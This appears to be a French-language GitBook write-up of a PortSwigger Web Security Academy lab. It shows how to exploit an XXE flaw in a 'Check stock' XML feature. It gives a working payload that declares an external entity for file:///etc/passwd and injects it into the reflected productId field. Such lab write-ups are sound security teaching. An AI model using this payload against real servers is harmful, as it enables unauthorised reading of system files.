---
icon: file-code
---

# XXE pour lire des fichiers avec des entités externes

### Exploiting XXE using external entities to retrieve files

{% embed url="https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-retrieve-files" %}

Exploiter une vulnérabilité XXE en déclarant une entité externe pour récupérer le contenu d’un fichier (ici `/etc/passwd`) à partir de la fonctionnalité **Check stock** qui parse du XML et renvoie les valeurs inattendues.

<figure><img src="../../.gitbook/assets/{A852E010-EDA9-406D-94D2-4EB4E19FC64A}.png" alt=""><figcaption></figcaption></figure>

La fonctionnalité envoie du XML comme ceci :

{% code overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
  <productId>
  2
  </productId>
<storeId>
  1
  </storeId>
</stockCheck>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{990372C5-B25E-40B1-A8E8-20901B618736}.png" alt=""><figcaption></figcaption></figure>

Si on remplace la valeur numérique de `<productId>` par une chaîne, cette valeur est reflétée dans la réponse (utile pour l’exploitation) :

```xml
<productId>
test
</productId>
```

<figure><img src="../../.gitbook/assets/{4BD6982A-23CF-492F-B64C-4C8C6D5126BB}.png" alt=""><figcaption></figcaption></figure>

1. Déclarer une entité externe dans une déclaration DOCTYPE qui pointe sur le fichier système.

```xml
<!DOCTYPE foo [<!ENTITY myFile SYSTEM "file:///etc/passwd">]>
```

2. Appeler cette entité dans le champ `<productId>` qui est renvoyé par l’application.

```
&myFile;
```

3. La réponse devrait alors contenir le contenu du fichier ciblé (`/etc/passwd`).

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY myFile SYSTEM "file:///etc/passwd">]>
<stockCheck>
  <productId>
  &myFile;
  </productId>
<storeId>
  1
  </storeId>
</stockCheck>
```

<figure><img src="../../.gitbook/assets/{E4A1281C-2B82-4A61-BB86-60D39A3E7ED9}.png" alt=""><figcaption></figcaption></figure>
